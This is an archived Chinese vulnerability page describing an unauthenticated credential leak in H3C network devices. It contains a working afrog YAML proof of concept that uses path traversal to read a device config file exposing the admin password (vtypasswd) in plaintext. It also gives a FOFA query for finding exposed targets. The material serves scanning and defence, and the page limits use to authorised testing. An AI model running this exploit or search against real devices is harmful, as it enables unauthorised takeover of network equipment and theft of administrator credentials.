---
title: 'h3c-information-leakage: H3C设备敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: h3c information leakage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-information-leakage.yaml
biupoc_url: https://poc.biu.life/ti/XZCefDXFu2HDqLqObvyE1mBq7p98Q_44lF3vmK-Jng5B0t7ebG0WsBNmXsxU1O9KQHK9ibrmzk6Gvh6Ey5zSZUCgNHxLmWv6UTAw3sQ-kw
references:
- https://www.gm7.org/archives/46101
- https://www.gm7.org/archives/44958
- https://www.gm7.org/archives/50002
- https://www.youxia.org/hp-h3c-huawei-switch-router-snmp-access-information-lose/
- https://zhiliao.h3c.com/questions/dispcont/292360
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/H3C-%E4%BC%81%E4%B8%9A%E8%B7%AF%E7%94%B1%E5%99%A8%EF%BC%88ER%E3%80%81ERG2%E3%80%81GR%E7%B3%BB%E5%88%97%EF%BC%89%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://www.tenablecloud.cn/plugins/nessus/62759
- https://cn-sec.com/archives/2733742.html
- https://www.ddpoc.com/DVB-2023-4596.html
- https://www.h3c.com/cn/d_202312/1978828_30003_0.htm
---

# h3c-information-leakage: H3C设备敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XZCefDXFu2HDqLqObvyE1mBq7p98Q_44lF3vmK-Jng5B0t7ebG0WsBNmXsxU1O9KQHK9ibrmzk6Gvh6Ey5zSZUCgNHxLmWv6UTAw3sQ-kw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：h3c information leakage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

未授权读取密码文件，可获取明文密码（用户名admin，密码：第二个数据包vtypasswd的值）fofa: "userLogin.asp" && server="H3C-Miniware-Webs"

## PoC

```yaml
id: h3c-information-leakage

info:
  name: H3C设备敏感信息泄露
  author: ifofor
  severity: high
  description: |-
    未授权读取密码文件，可获取明文密码（用户名admin，密码：第二个数据包vtypasswd的值）
    fofa: "userLogin.asp" && server="H3C-Miniware-Webs"
  tags: h3c,information-leakage
  created: 2023/07/25

rules:
  r0:
    request:
      method: GET
      path: /userLogin.asp
    expression: response.status == 200 && response.body.bcontains(b'H3C Corporation')
    output:
      search: '"(?P<title2>(?<=<title>)[A-Z^](.+)[0-9A-Z])".bsubmatch(response.body)'
      name: search["title2"]
  r1:
    request:
      method: GET
      path: /userLogin.asp/../actionpolicy_status/../{{name}}.cfg
    expression: response.status == 200 && response.body.bcontains(b'vtypasswd=')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_h3c-information-leakage-h3c设备敏感信息泄露.yaml`](../../pocs/2025/2025_h3c-information-leakage-h3c设备敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-information-leakage.yaml
- https://www.gm7.org/archives/46101
- https://www.gm7.org/archives/44958
- https://www.gm7.org/archives/50002
- https://www.youxia.org/hp-h3c-huawei-switch-router-snmp-access-information-lose/
- https://zhiliao.h3c.com/questions/dispcont/292360
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/H3C-%E4%BC%81%E4%B8%9A%E8%B7%AF%E7%94%B1%E5%99%A8%EF%BC%88ER%E3%80%81ERG2%E3%80%81GR%E7%B3%BB%E5%88%97%EF%BC%89%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://www.tenablecloud.cn/plugins/nessus/62759
- https://cn-sec.com/archives/2733742.html
- https://www.ddpoc.com/DVB-2023-4596.html
- https://www.h3c.com/cn/d_202312/1978828_30003_0.htm
